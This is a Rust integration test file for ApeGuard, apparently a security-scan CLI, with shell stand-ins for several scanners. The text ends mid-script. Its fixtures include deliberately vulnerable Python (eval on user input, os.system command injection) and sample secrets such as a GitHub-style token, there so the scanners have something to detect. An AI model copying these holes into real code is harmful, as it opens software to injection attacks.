// ApeGuard Integration Tests
use assert_cmd::Command;
use predicates::prelude::*;

const BINARY: &str = "apeguard";

/// Exit codes of a scan with whatever scanners this machine has: 2 when none of
/// them could run. Tests of the exit code itself use stand-in scanners.
fn ran_or_nothing_installed() -> impl Predicate<i32> {
    predicate::in_iter([0, 2])
}

#[test]
fn test_version() {
    let mut cmd = Command::cargo_bin(BINARY).unwrap();
    cmd.arg("version")
        .assert()
        .success()
        .stdout(predicate::str::contains("ApeGuard v"))
        .stdout(predicate::str::contains("Elastic-2.0"));
}

#[test]
fn test_init_creates_config() {
    let tmpdir = tempfile::tempdir().expect("failed to create temp dir for integration test");
    let mut cmd = Command::cargo_bin(BINARY).unwrap();
    cmd.arg("init").arg(tmpdir.path()).assert().success();

    // Check config file was created
    let config_path = tmpdir.path().join(".apeguard.yaml");
    assert!(config_path.exists(), "Config file should exist after init");

    // Verify content
    let content = std::fs::read_to_string(config_path).unwrap();
    assert!(content.contains("ApeGuard"));
}

#[test]
fn test_init_fails_if_exists() {
    let tmpdir = tempfile::tempdir().expect("failed to create temp dir for integration test");
    let config_path = tmpdir.path().join(".apeguard.yaml");
    std::fs::write(&config_path, "existing: true").unwrap();

    let mut cmd = Command::cargo_bin(BINARY).unwrap();
    cmd.arg("init")
        .arg(tmpdir.path())
        .assert()
        .failure()
        .stderr(predicate::str::contains("already exists"));
}

#[test]
fn test_completions_bash() {
    let mut cmd = Command::cargo_bin(BINARY).unwrap();
    cmd.args(["completions", "bash"])
        .assert()
        .success()
        .stdout(predicate::str::contains("complete"));
}

#[test]
fn test_completions_zsh() {
    let mut cmd = Command::cargo_bin(BINARY).unwrap();
    cmd.args(["completions", "zsh"]).assert().success();
}

#[test]
fn test_config_validate() {
    let mut cmd = Command::cargo_bin(BINARY).unwrap();
    cmd.args(["config", "validate"]).assert().success();
}

#[test]
fn test_config_paths() {
    let mut cmd = Command::cargo_bin(BINARY).unwrap();
    cmd.args(["config", "paths"])
        .assert()
        .success()
        .stdout(predicate::str::contains(".apeguard.yaml"));
}

#[test]
fn test_scan_on_empty_dir() {
    let tmpdir = tempfile::tempdir().expect("failed to create temp dir for integration test");
    let mut cmd = Command::cargo_bin(BINARY).unwrap();
    cmd.args(["scan", tmpdir.path().to_str().unwrap(), "--layers", "1"])
        .assert()
        .code(ran_or_nothing_installed())
        .stdout(predicate::str::contains("═══ ApeGuard Scan "));
}

#[test]
fn test_scan_with_config() {
    let tmpdir = tempfile::tempdir().expect("failed to create temp dir for integration test");

    // Create a config file
    let config = r#"
layers:
  - 1
  - 2
severity: "high"
"#;
    std::fs::write(tmpdir.path().join(".apeguard.yaml"), config).unwrap();

    // Init should fail since config exists
    let mut cmd = Command::cargo_bin(BINARY).unwrap();
    cmd.args(["init", tmpdir.path().to_str().unwrap()])
        .assert()
        .failure();
}

#[test]
fn test_help_output() {
    let mut cmd = Command::cargo_bin(BINARY).unwrap();
    cmd.arg("--help")
        .assert()
        .success()
        .stdout(predicate::str::contains("Security posture assessment"))
        .stdout(predicate::str::contains("scan"))
        .stdout(predicate::str::contains("report"))
        .stdout(predicate::str::contains("init"))
        .stdout(predicate::str::contains("version"));
}

#[test]
fn test_scan_help() {
    let mut cmd = Command::cargo_bin(BINARY).unwrap();
    cmd.args(["scan", "--help"])
        .assert()
        .success()
        .stdout(predicate::str::contains("--layers"))
        .stdout(predicate::str::contains("--severity"))
        .stdout(predicate::str::contains("--format"));
}

#[test]
fn test_full_scan_with_findings_and_formats() {
    let tmpdir = tempfile::tempdir().expect("failed to create temp dir for integration test");

    // Create test files with known vulnerabilities
    // Gitleaks should detect the API key pattern
    std::fs::write(
        tmpdir.path().join("config.py"),
        r#"
# Test configuration file with secrets
API_KEY = "sk-aaaaaabbbbbbccccccccccdddddddd"
password = "hunter2"
db_url = "postgresql://admin:secret123@localhost:5432/mydb"
"#,
    )
    .unwrap();

    // Semgrep should detect eval() usage
    std::fs::write(
        tmpdir.path().join("app.py"),
        r#"
import os

def process_input(user_input):
    # Insecure eval usage
    result = eval(user_input)
    return result

def run_command(cmd):
    # Command injection
    os.system(cmd)
    return True
"#,
    )
    .unwrap();

    // Create a simple file to ensure enough content
    std::fs::write(
        tmpdir.path().join("README.md"),
        "# Test Project\nJust a test.",
    )
    .unwrap();

    // Run scan with all formats
    let output_dir = tmpdir.path().join("reports");
    let mut cmd = Command::cargo_bin(BINARY).unwrap();
    cmd.args([
        "scan",
        tmpdir.path().to_str().unwrap(),
        "--layers",
        "1,2", // Gitleaks + Semgrep (skip Trivy for speed)
        "--format",
        "md,json,sarif",
        "--output-dir",
        output_dir.to_str().unwrap(),
    ])
    .assert()
    .code(ran_or_nothing_installed())
    .stdout(predicate::str::contains("═══ ApeGuard Scan "));

    // Verify markdown reports were generated
    assert!(
        output_dir.join("technical-report.md").exists(),
        "Technical report should exist"
    );
    assert!(
        output_dir.join("executive-report.md").exists(),
        "Executive report should exist"
    );
    assert!(
        output_dir.join("roadmap-report.md").exists(),
        "Roadmap report should exist"
    );

    // Verify JSON report was generated
    let json_path = output_dir.join("apeguard-report.json");
    assert!(json_path.exists(), "JSON report should exist");
    let json_content = std::fs::read_to_string(&json_path).unwrap();
    let json_parsed: serde_json::Value =
        serde_json::from_str(&json_content).expect("JSON report should be valid JSON");
    assert!(
        json_parsed["findings"].is_array(),
        "JSON should contain findings array"
    );
    assert!(
        json_parsed["scorecard"].is_object() || json_parsed["scorecard"].is_null(),
        "JSON should contain a scorecard, or null when a check didn't run"
    );

    // Verify SARIF report was generated
    let sarif_path = output_dir.join("apeguard-report.sarif");
    assert!(sarif_path.exists(), "SARIF report should exist");
    let sarif_content = std::fs::read_to_string(&sarif_path).unwrap();
    let sarif_parsed: serde_json::Value =
        serde_json::from_str(&sarif_content).expect("SARIF report should be valid JSON");
    assert_eq!(sarif_parsed["version"], "2.1.0");
    assert!(
        sarif_parsed["runs"].is_array(),
        "SARIF should contain runs array"
    );
    assert!(
        sarif_parsed["runs"][0]["results"].is_array(),
        "SARIF should contain results array"
    );

    // Now test report regeneration from cache
    let report_dir = tmpdir.path().join("regen-reports");
    let mut cmd = Command::cargo_bin(BINARY).unwrap();
    cmd.args([
        "report",
        tmpdir.path().to_str().unwrap(),
        "--output-dir",
        report_dir.to_str().unwrap(),
    ])
    .assert()
    .success()
    .stdout(predicate::str::contains("ApeGuard Report Regeneration"));

    // Verify regenerated reports
    assert!(
        report_dir.join("technical-report.md").exists(),
        "Regenerated technical report should exist"
    );
}

#[test]
fn test_resume_reloads_findings_from_previous_run() {
    // Regression test for the resume bug: `--resume` must reload findings
    // persisted by the previous run. With all layers already complete, a
    // resumed scan must regenerate the SAME findings — not an empty report.
    let tmpdir = tempfile::tempdir().expect("failed to create temp dir for integration test");

    // Seed a leaky token so layer 1 (Gitleaks) reliably finds it. Scanners not
    // installed on the machine report "not installed" and are still recorded
    // in the JSONL, so resume works regardless of which scanners are present.
    std::fs::write(
        tmpdir.path().join("secrets.env"),
        "token = \"ghp_R8qYv2XwB7nK4mT9zJcL3dF6aS1hG0qW5e\"\n",
    )
    .unwrap();

    let target = tmpdir.path().to_str().unwrap().to_string();
    let output_dir = tmpdir.path().join("reports");
    let output_dir_str = output_dir.to_str().unwrap().to_string();

    // Run 1: full scan (no cache so the run is deterministic)
    let mut cmd = Command::cargo_bin(BINARY).unwrap();
    cmd.args([
        "scan",
        &target,
        "--layers",
        "1",
        "--no-cache",
        "--format",
        "md,json",
        "--output-dir",
        &output_dir_str,
    ])
    .assert()
    .code(ran_or_nothing_installed());

    // The JSONL must contain a status line per scanner — "complete" when the
    // scanner ran, "skipped" when its binary isn't installed (e.g. CI runners
    // without gitleaks). Either way the resume machinery has something to read.
    let jsonl_path = output_dir.join("found_findings.jsonl");
    assert!(
        jsonl_path.exists(),
        "found_findings.jsonl should exist after a scan"
    );
    let jsonl = std::fs::read_to_string(&jsonl_path).unwrap();
    let has_complete = jsonl.contains("\"status\":\"complete\"");
    // CI runners may report "skipped" (binary absent) or "error" (binary
    // present but failing) — both are valid per-scanner outcomes.
    let has_skipped = jsonl.contains("\"status\":\"skipped\"");
    let has_error = jsonl.contains("\"status\":\"error\"");
    assert!(
        has_complete || has_skipped || has_error,
        "JSONL should contain scanner status lines, got: {jsonl}"
    );

    // Count finding lines in run 1. Nonzero only on machines where a layer-1
    // scanner (gitleaks/trufflehog) is actually installed and detects the token.
    let finding_lines_run1 = jsonl
        .lines()
        .filter(|l| l.contains("\"status\":\"finding\"") || l.contains("\"status\": \"finding\""))
        .count();

    // Run 2: resume with all layers already complete. When run 1 produced
    // findings, the report must NOT be empty — resume reloads persisted
    // results. (On CI with no scanners installed the reload path is still
    // exercised; the finding-count equality is vacuously 0 == 0.)
    let json_report = output_dir.join("apeguard-report.json");
    let before: serde_json::Value =
        serde_json::from_str(&std::fs::read_to_string(&json_report).expect("run-1 JSON report"))
            .expect("run-1 JSON should parse");

    let mut cmd = Command::cargo_bin(BINARY).unwrap();
    cmd.args([
        "scan",
        &target,
        "--layers",
        "1",
        "--resume",
        "--no-cache",
        "--format",
        "md,json",
        "--output-dir",
        &output_dir_str,
    ])
    .assert()
    .code(ran_or_nothing_installed());

    let after: serde_json::Value =
        serde_json::from_str(&std::fs::read_to_string(&json_report).expect("resumed JSON report"))
            .expect("resumed JSON should parse");

    assert_eq!(
        before["findings"].as_array().map(|a| a.len()),
        after["findings"].as_array().map(|a| a.len()),
        "resumed scan must reload the same findings as the original run \
         (empty reports on full resume were the pre-fix bug)"
    );
    if has_complete {
        // At least one scanner actually ran — the JSONL must have persisted its
        // findings so the resumed scan could reload them.
        assert!(
            finding_lines_run1 > 0,
            "a completed scanner must persist finding lines for resume"
        );
    }
}

#[test]
fn test_scan_id_consistent_between_report_and_cache() {
    // Regression test for the dual-scan-ID bug: the scan ID printed in reports
    // must be the same ID stored in the cache, so `report --snapshot <id>` and
    // `compare <id>` work with the ID the user can actually see.
    let tmpdir = tempfile::tempdir().expect("failed to create temp dir for integration test");
    std::fs::write(
        tmpdir.path().join("config.py"),
        "API_KEY = \"sk-aaaaaabbbbbbccccccccccdddddddd\"",
    )
    .unwrap();

    let target = tmpdir.path().to_str().unwrap().to_string();
    let output_dir = tmpdir.path().join("reports");
    let output_dir_str = output_dir.to_str().unwrap().to_string();

    let mut cmd = Command::cargo_bin(BINARY).unwrap();
    cmd.args([
        "scan",
        &target,
        "--layers",
        "1",
        "--format",
        "md,json",
        "--output-dir",
        &output_dir_str,
    ])
    .assert()
    .code(ran_or_nothing_installed());

    // The JSON report carries the canonical scan ID
    let json_report = output_dir.join("apeguard-report.json");
    let report: serde_json::Value =
        serde_json::from_str(&std::fs::read_to_string(&json_report).expect("JSON report"))
            .expect("JSON should parse");
    let scan_id = report["summary"]["scan_id"]
        .as_str()
        .expect("scan_id in JSON report")
        .to_string();

    assert!(
        scan_id.starts_with("scan_"),
        "scan ID should use the canonical scan_{{timestamp}} format, got: {scan_id}"
    );

    // That same ID must be usable as a snapshot for report regeneration —
    // before the fix this failed with "Scan snapshot ... not found in cache".
    let regen_dir = tmpdir.path().join("regen-by-id");
    let mut cmd = Command::cargo_bin(BINARY).unwrap();
    cmd.args([
        "report",
        &target,
        "--snapshot",
        &scan_id,
        "--output-dir",
        regen_dir.to_str().unwrap(),
    ])
    .assert()
    .success()
    .stdout(predicate::str::contains(&scan_id));

    assert!(
        regen_dir.join("technical-report.md").exists(),
        "report --snapshot <id from report> should regenerate reports"
    );
}

/// Scans with stand-in scanners, so that the result is the same on every machine
#[cfg(unix)]
mod stand_in_scanners {
    use super::*;
    use std::os::unix::fs::PermissionsExt;
    use std::path::{Path, PathBuf};

    const SECRET: &str = "made-up-secret-value-1234567890";

    /// Writes the report that Gitleaks writes when it finds one secret
    const GITLEAKS_FINDS_ONE: &str = r#"#!/bin/sh
[ "$1" = version ] && echo 0.0.0 && exit 0
while [ $# -gt 0 ]; do [ "$1" = --report-path ] && out="$2"; shift; done
cat >"$out" <<'JSON'
[{"Description":"Generic API key","StartLine":3,"EndLine":3,"File":"config.py",
"Match":"key = made-up-secret-value-1234567890","Secret":"made-up-secret-value-1234567890",
"RuleID":"generic-api-key","Fingerprint":"config.py:generic-api-key:3"}]
JSON
exit 1
"#;
    const GITLEAKS_FINDS_NOTHING: &str = r#"#!/bin/sh
[ "$1" = version ] && echo 0.0.0 && exit 0
while [ $# -gt 0 ]; do [ "$1" = --report-path ] && out="$2"; shift; done
echo "[]" >"$out"
"#;
    /// Fails without any output, like Semgrep when it can't load its rules
    const FAILS: &str = "#!/bin/sh\necho 'could not start' >&2\nexit 7\n";

    struct Machine {
        dir: tempfile::TempDir,
    }

    impl Machine {
        fn new(scanners: &[(&str, &str)]) -> Self {
            let dir = tempfile::tempdir().unwrap();
            for sub in ["bin", "home", "code"] {
                std::fs::create_dir(dir.path().join(sub)).unwrap();
            }
            for (name, script) in scanners {
                let path = dir.path().join("bin").join(name);
                std::fs::write(&path, script).unwrap();
                std::fs::set_permissions(&path, std::fs::Permissions::from_mode(0o755)).unwrap();
            }
            // Only what the stand-ins need, so that no real scanner is found
            for tool in ["cat", "echo", "sh"] {
                let real = ["/bin", "/usr/bin"]
                    .iter()
                    .map(|d| Path::new(d).join(tool))
                    .find(|p| p.exists());
                if let Some(real) = real {
                    std::os::unix::fs::symlink(real, dir.path().join("bin").join(tool)).unwrap();
                }
            }
            Self { dir }
        }

        fn path(&self, sub: &str) -> PathBuf {
            self.dir.path().join(sub)
        }

        fn run(&self, args: &[&str]) -> assert_cmd::assert::Assert {
            Command::cargo_bin(BINARY)
                .unwrap()
                .current_dir(self.dir.path())
                .env("PATH", self.path("bin"))
                .env("HOME", self.path("home"))
                .args(args)
                .assert()
        }

        fn scan(&self, layers: &str, extra: &[&str]) -> assert_cmd::assert::Assert {
            let mut args = vec!["scan", "code", "--layers", layers, "--output-dir", "out"];
            args.extend(["--format", "md,json,sarif,html"]);
            args.extend(extra);
            self.run(&args)
        }

        fn report(&self) -> serde_json::Value {
            let json = std::fs::read_to_string(self.path("out/apeguard-report.json")).unwrap();
            serde_json::from_str(&json).unwrap()
        }

        /// The contents of every file below a folder, also of binary ones
        fn all_text(&self, sub: &str) -> String {
            fn read(dir: &Path, text: &mut String) {
                for entry in std::fs::read_dir(dir).unwrap() {
                    let path = entry.unwrap().path();
                    if path.is_dir() {
                        read(&path, text);
                    } else {
                        text.push_str(&String::from_utf8_lossy(&std::fs::read(path).unwrap()));
                    }
                }
            }
            let mut text = String::new();
            read(&self.path(sub), &mut text);
            text
        }
    }

    #[test]
    fn nothing_installed_is_an_error_not_a_perfect_score() {
        let machine = Machine::new(&[]);
        machine
            .scan("1", &[])
            .code(2)
            .stdout(predicate::str::contains("ApeGuard Scan Incomplete"))
            .stderr(predicate::str::contains("betterleaks: not installed"));

        let report = machine.report();
        assert!(report["scorecard"].is_null());
        assert!(report["summary"]["zt_scorecard"].is_null());
        assert_eq!(report["summary"]["scanners_used"], serde_json::json!([]));
        assert_eq!(
            report["summary"]["scanners_not_run"][0],
            serde_json::json!({"name": "betterleaks", "reason": "not installed"})
        );
        let text = machine.all_text("out");
        assert!(text.contains("Not scored"));
        assert!(!text.contains("/ 1200") && !text.contains("\"overall_score\""));

        // Nor does the report made from the cache
        machine
            .run(&[
                "report",
                "code",
                "--format",
                "json",
                "--output-dir",
                "again",
            ])
            .success();
        let text = machine.all_text("again");
        assert!(text.contains("Not scored"));
        assert!(!text.contains("/ 1200") && !text.contains("\"overall_score\""));
    }

    #[test]
    fn one_secrets_scanner_is_enough_for_a_score() {
        let machine = Machine::new(&[("gitleaks", GITLEAKS_FINDS_NOTHING)]);
        machine
            .scan("1", &["--fail-on", "high"])
            .success()
            .stdout(predicate::str::contains("ApeGuard Scan Complete"))
            .stdout(predicate::str::contains("Not run: trufflehog"));
        assert_eq!(machine.report()["scorecard"]["overall_score"], 1200);
    }

    #[test]
    fn severity_does_not_weaken_fail_on() {
        let semgrep = SEMGREP_WITH_COMMENT;
        let machine = Machine::new(&[("semgrep", semgrep)]);
        let gate = ["--strict", "--severity", "critical", "--fail-on"];
        let scan = |fail_on, extra: &[&str]| {
            let args = [&gate[..], &[fail_on], extra].concat();
            machine.scan("2", &args)
        };
        scan("high", &[])
            .code(1)
            .stderr(predicate::str::contains("--severity leaves them out"));
        assert_eq!(machine.report()["findings"], serde_json::json!([]));
        scan("critical", &[]).success();

        // A policy can still let a finding pass
        let policies = machine.path("home/.apeguard/policies");
        std::fs::create_dir_all(&policies).unwrap();
        let allow = r#"package apeguard
policy_actions contains entry if {
    some f in input.findings
    entry := {"finding_id": f.id, "action": "downgrade", "severity": "Low"}
}
"#;
        std::fs::write(policies.join("p.rego"), allow).unwrap();
        scan("high", &["--policy"]).success();
    }

    #[test]
    fn a_scanner_that_fails_silently_counts_as_not_run() {
        let machine = Machine::new(&[("gitleaks", GITLEAKS_FINDS_NOTHING), ("semgrep", FAILS)]);
        // Part of the scan worked: no error unless the exit code is used as a gate
        machine.scan("1,2", &[]).success();
        let report = machine.report();
        assert!(report["scorecard"].is_null());
        assert!(report["summary"]["scanners_not_run"]
            .as_array()
            .unwrap()
            .contains(&serde_json::json!({"name": "semgrep", "reason": "failed"})));

        machine
            .scan("1,2", &["--fail-on", "high"])
            .code(2)
            .stderr(predicate::str::contains("semgrep: failed"));
    }

    #[test]
    fn secrets_are_never_written_to_disk() {
        let machine = Machine::new(&[("gitleaks", GITLEAKS_FINDS_ONE)]);
        machine.scan("1", &[]).success();
        assert_eq!(machine.report()["findings"][0]["file"], "config.py");

        for folder in ["out", "home"] {
            let text = machine.all_text(folder);
            assert!(text.contains("generic-api-key"), "{folder} has the finding");
            for part in [SECRET, &SECRET[..20], &SECRET[..8]] {
                assert!(!text.contains(part), "{folder} holds part of the secret");
            }
        }
    }

    /// GitHub rejects a SARIF report with null in it
    #[test]
    fn sarif_with_findings_is_valid_for_github() {
        fn has_null(value: &serde_json::Value) -> bool {
            match value {
                serde_json::Value::Null => true,
                serde_json::Value::Array(items) => items.iter().any(has_null),
                serde_json::Value::Object(fields) => fields.values().any(has_null),
                _ => false,
            }
        }
        let machine = Machine::new(&[("gitleaks", GITLEAKS_FINDS_ONE)]);
        machine.scan("1", &[]).success();
        let sarif = std::fs::read_to_string(machine.path("out/apeguard-report.sarif")).unwrap();
        let sarif: serde_json::Value = serde_json::from_str(&sarif).unwrap();
        let run = &sarif["runs"][0];
        // Property bags may hold anything
        assert!(!has_null(&run["tool"]["driver"]["rules"]));
        let result = &run["results"][0];
        assert!(!has_null(&result["locations"]));
        assert_eq!(result["ruleId"], run["tool"]["driver"]["rules"][0]["id"]);
    }

    impl Machine {
        /// Runs a command with these settings in the config file
        fn run_with_config(&self, config: &str, args: &[&str]) -> assert_cmd::assert::Assert {
            std::fs::write(self.path("settings.yaml"), config).unwrap();
            let mut all = vec!["--config", "settings.yaml"];
            all.extend(args);
            self.run(&all)
        }
    }

    const SECRETS_ONLY: &str = "layers: [1]
report:
  formats: [json]
  types: [exec]
output_dir: from-config
";

    #[test]
    fn scan_uses_the_config_file() {
        let machine = Machine::new(&[("gitleaks", GITLEAKS_FINDS_ONE)]);
        machine
            .run_with_config(SECRETS_ONLY, &["scan", "code"])
            .success();
        let out = machine.path("from-config");
        assert!(out.join("apeguard-report.json").exists());
        assert!(out.join("executive-report.md").exists());
        assert!(!out.join("technical-report.md").exists());
        let json = std::fs::read_to_string(out.join("apeguard-report.json")).unwrap();
        assert!(!json.contains("semgrep"), "only layer 1 was asked for");

        // The report command uses the same settings
        std::fs::remove_dir_all(&out).unwrap();
        machine.run_with_config(SECRETS_ONLY, &["report"]).success();
        assert!(out.join("apeguard-report.json").exists());
        assert!(!out.join("technical-report.md").exists());
    }

    #[test]
    fn options_win_over_the_config_file() {
        let machine = Machine::new(&[("gitleaks", GITLEAKS_FINDS_ONE)]);
        let config = "layers: [2]\nseverity: critical\noutput_dir: from-config\n";
        let options = ["--layers", "1", "--severity", "all", "--output-dir", "out"];
        let mut args = vec!["scan", "code", "--format", "json"];
        args.extend(options);
        machine.run_with_config(config, &args).success();
        assert!(!machine.path("from-config").exists());
        assert_eq!(machine.report()["findings"][0]["file"], "config.py");
    }

    #[test]
    fn severity_in_the_config_file_filters_findings() {
        let machine = Machine::new(&[("gitleaks", GITLEAKS_FINDS_ONE)]);
        let args = [
            "scan",
            "code",
            "--layers",
            "1",
            "--format",
            "json",
            "--output-dir",
            "out",
        ];
        machine
            .run_with_config("severity: critical\n", &args)
            .success();
        assert_eq!(
            machine.report()["findings"].as_array().map(Vec::len),
            Some(0)
        );
    }

    #[test]
    fn wrong_settings_are_an_error() {
        let machine = Machine::new(&[("gitleaks", GITLEAKS_FINDS_NOTHING)]);
        for config in [
            "severity: hihg\n",
            "report:\n  formats: [pdf]\n  types: [tech]\n",
            "report:\n  formats: [md]\n  types: [technical]\n",
        ] {
            for args in [&["scan", "code"][..], &["config", "validate"][..]] {
                machine.run_with_config(config, args).code(1);
            }
        }
        Command::cargo_bin(BINARY)
            .unwrap()
            .current_dir(machine.path("code"))
            .env("HOME", machine.path("home"))
            .env("APEGUARD_LAYERS", "1,secrets")
            .args(["config", "validate"])
            .assert()
            .code(1);
    }

    #[test]
    fn context_drift_option_adds_layer_8() {
        let drifts = |extra: &[&str], config: &str| {
            let machine = Machine::new(&[("gitleaks", GITLEAKS_FINDS_NOTHING)]);
            let claim = "# Project\n\n## Dependencies\n- We use React v18.2\n";
            std::fs::write(machine.path("code/AGENTS.md"), claim).unwrap();
            let mut args = vec!["scan", "code", "--layers", "1", "--format", "json"];
            args.extend(["--output-dir", "out"]);
            args.extend(extra);
            machine.run_with_config(config, &args).success();
            // The finding is about the scanned folder, not the current one
            machine.report()["findings"]
                .to_string()
                .contains("We use React")
        };
        assert!(!drifts(&[], ""));
        assert!(drifts(&["--context-drift"], ""));
        let config =
            "context_drift:\n  enabled: true\n  include_unknown: false\n  max_findings: 9\n";
        assert!(drifts(&[], config));
    }

    /// Behaves like Checkov: exits with 1 when it finds something, and obeys a
    /// config file in the current folder or in the one after `--directory`
    const CHECKOV_FINDS_ONE: &str = r#"#!/bin/sh
[ "$1" = --version ] && echo 3.4.14 && exit 0
[ -e .checkov.yaml ] && echo '{"passed":0,"failed":0}' && exit 0
for arg in "$@"; do
  case "$arg" in
    --directory) echo '{"passed":0,"failed":0}'; exit 0 ;;
    --directory=*) dir="${arg#--directory=}" ;;
  esac
done
[ -e "$dir/main.tf" ] || { echo '{"passed":0,"failed":0}'; exit 0; }
echo '[{"check_type":"terraform","results":{"failed_checks":[{"check_id":"CKV_AWS_24",
"check_name":"Open SSH port","severity":null,"file_path":"/main.tf",
"file_abs_path":"'"$dir"'/main.tf","file_line_range":[5,12]}]},
"summary":{"failed":1,"parsing_errors":0}}]'
exit 1
"#;

    /// Behaves like Betterleaks 2: needs a mode for folders or git, and gives
    /// exit code 2 when it didn't finish
    const BETTERLEAKS: &str = r#"#!/bin/sh
[ "$1" = version ] && echo 2.0.3 && exit 0
mode="$1"; state=complete; code=1
case "$mode" in fs|git) ;; *) echo "unknown command" >&2; exit 2 ;; esac
shift
while [ $# -gt 0 ]; do
  case "$1" in
    --output) out="$2"; shift ;;
    --validate=false) no_validate=1 ;;
    --analyze=false) no_analyze=1 ;;
    --no-allow-signatures) strict=1 ;;
    --*) ;;
    *) src="$1" ;;
  esac
  shift
done
[ "$no_validate$no_analyze" = 11 ] || { echo "would send the secrets away" >&2; exit 2; }
[ -e "$src/unreadable" ] && state=incomplete && code=2
finding() {
  echo '{"rule_id":"'"$1"'","description":"d","confidence":"high",
  "match":{"full":"made-up-secret-value-1234567890","value":"made-up-secret-value-1234567890"},
  "attributes":{"resource":"'"$mode"'"},"location":{"path":"'"$2"'config.py","start_line":3}}'
}
case "$mode" in git) folder= ;; *) folder="$src/" ;; esac
{
  echo '{"schema_version":"1","findings":['
  finding "$mode-token" "$folder"
  [ -n "$strict" ] && echo "," && finding excluded-token "$folder"
  echo '],"scan":{"state":"'"$state"'"}}'
} >"$out"
exit $code
"#;

    #[test]
    fn betterleaks_replaces_gitleaks() {
        let machine = Machine::new(&[
            ("betterleaks", BETTERLEAKS),
            ("gitleaks", GITLEAKS_FINDS_ONE),
        ]);
        machine.scan("1", &[]).success();
        assert_eq!(finding_rules(&machine), ["fs-token"]);
        assert_eq!(machine.report()["findings"][0]["file"], "code/config.py");
        assert!(!machine.all_text("out").contains(SECRET));
        assert!(!machine.all_text("home").contains(SECRET));
    }

    #[test]
    fn betterleaks_scans_the_history_of_a_repository() {
        let machine = Machine::new(&[("betterleaks", BETTERLEAKS)]);
        std::fs::create_dir(machine.path("code/.git")).unwrap();
        machine.scan("1", &["--strict"]).success();
        let mut rules = finding_rules(&machine);
        rules.sort();
        assert_eq!(rules, ["excluded-token", "git-token"]);
    }

    #[test]
    fn betterleaks_that_did_not_finish_is_not_clean() {
        let machine = Machine::new(&[("betterleaks", BETTERLEAKS)]);
        std::fs::write(machine.path("code/unreadable"), "").unwrap();
        machine
            .scan("1", &[])
            .code(2)
            .stderr(predicate::str::contains("betterleaks: failed"));
    }

    #[test]
    fn gitleaks_stays_when_it_was_set_up_on_purpose() {
        let machine = Machine::new(&[
            ("betterleaks", BETTERLEAKS),
            ("gitleaks", GITLEAKS_FINDS_ONE),
        ]);
        let config = format!(
            "layers: [1]\noutput_dir: out\nreport:\n  formats: [json]\n  types: [exec]\nbinaries:\n  gitleaks: {}\n",
            machine.path("bin/gitleaks").display()
        );
        machine
            .run_with_config(&config, &["scan", "code"])
            .success();
        assert_eq!(finding_rules(&machine), ["generic-api-key"]);
    }

    /// Behaves like zizmor: obeys comments, `.gitignore` and settings unless told
    /// otherwise, skips a file that it can't read unless told to be strict, and
    /// has its own exit codes for findings (10 to 14) and nothing to check (3)
    const ZIZMOR: &str = r#"#!/bin/sh
[ "$1" = --version ] && echo "zizmor 1.34.0" && exit 0
for arg in "$@"; do
  case "$arg" in
    --offline) offline=1 ;;
    --no-config) no_config=1 ;;
    --collect=all) all=1 ;;
    --no-ignores) no_ignores=1 ;;
    --strict-collection) strict=1 ;;
    /*) dir="$arg" ;;
  esac
done
[ -n "$offline" ] || { echo "would use the network" >&2; exit 1; }
[ -n "$all" ] || { echo '[]'; exit 0; }
[ -n "$no_config" ] || [ -n "$ZIZMOR_CONFIG" ] || { echo '[]'; exit 0; }
w="$dir/.github/workflows"
[ -e "$w/crash.yml" ] && { echo "crashed" >&2; exit 1; }
[ -e "$w/broken.yml" ] && [ -n "$strict" ] && { echo "failed to load" >&2; exit 1; }
[ -e "$w/a.yml" ] || { echo "no inputs collected" >&2; exit 3; }
finding() {
  echo '{"ident":"'"$1"'","desc":"d","url":"u","determinations":{"confidence":"High","severity":"High"},
  "locations":[{"symbolic":{"key":{"Local":{"verbatim_path":"'"$w"'/a.yml"}},"kind":"Primary"},
  "concrete":{"location":{"start_point":{"row":6,"column":2}},"feature":"made-up-secret-value-1234567890"}}]}'
}
echo "["; finding template-injection
[ -n "$no_ignores" ] && echo "," && finding unpinned-uses
echo "]"
exit 14
"#;

    fn machine_with_workflows(files: &[&str]) -> Machine {
        let machine = Machine::new(&[("zizmor", ZIZMOR)]);
        std::fs::create_dir_all(machine.path("code/.github/workflows")).unwrap();
        for file in files {
            let file = format!("code/.github/workflows/{file}");
            std::fs::write(machine.path(&file), "").unwrap();
        }
        machine
    }

    #[test]
    fn workflow_layer_reports_the_file_below_the_scanned_folder() {
        let machine = machine_with_workflows(&["a.yml"]);
        machine.scan("13", &[]).success();
        assert_eq!(finding_rules(&machine), ["template-injection"]);
        let finding = &machine.report()["findings"][0];
        assert_eq!(finding["file"], ".github/workflows/a.yml");
        assert_eq!(finding["line"], 7);
        assert!(!machine.all_text("out").contains(SECRET));
    }

    #[test]
    fn workflow_layer_accepts_a_folder_without_workflows() {
        let machine = machine_with_workflows(&[]);
        machine.scan("13", &[]).success();
        assert!(finding_rules(&machine).is_empty());
    }

    #[test]
    fn workflow_layer_reports_ignored_problems_when_strict() {
        let machine = machine_with_workflows(&["a.yml"]);
        machine.scan("13", &["--strict"]).success();
        let mut rules = finding_rules(&machine);
        rules.sort();
        assert_eq!(rules, ["template-injection", "unpinned-uses"]);
    }

    #[test]
    fn workflow_layer_reports_that_a_file_was_not_checked() {
        let machine = machine_with_workflows(&["a.yml", "broken.yml"]);
        machine.scan("13", &[]).success();
        let mut rules = finding_rules(&machine);
        rules.sort();
        assert_eq!(rules, ["ZIZMOR-UNREADABLE", "template-injection"]);
    }

    #[test]
    fn workflow_layer_that_checked_nothing_is_not_clean() {
        for files in [["broken.yml"], ["crash.yml"]] {
            let machine = machine_with_workflows(&files);
            machine
                .scan("13", &[])
                .failure()
                .stderr(predicate::str::contains("zizmor: failed"));
        }
    }

    /// Behaves like OSV-Scanner: sends package names away unless it is offline, obeys
    /// settings and `.gitignore` unless told otherwise, and has one exit code for
    /// a file that it can't read and for a list that it can't download
    const OSV_SCANNER: &str = r#"#!/bin/sh
[ "$1" = --version ] && echo "osv-scanner version: 2.8.1" && exit 0
while [ $# -gt 0 ]; do
  case "$1" in
    --offline) offline=1 ;;
    --download-offline-databases) download=1 ;;
    --no-ignore) no_ignore=1 ;;
    --config) config="$2"; shift ;;
    /*) dir="$1" ;;
  esac
  shift
done
[ -n "$offline" ] || { echo "would send the packages away" >&2; exit 127; }
[ -n "$download" ] && [ -n "$no_ignore" ] && [ -f "$config" ] || { echo '{"results":[]}'; exit 0; }
code=0
if [ -e "$dir/no-network" ]; then
  echo "Error running vulnmatch/osvlocal enricher: could not load db for npm ecosystem" >&2; code=127
fi
if [ -e "$dir/broken/package-lock.json" ]; then
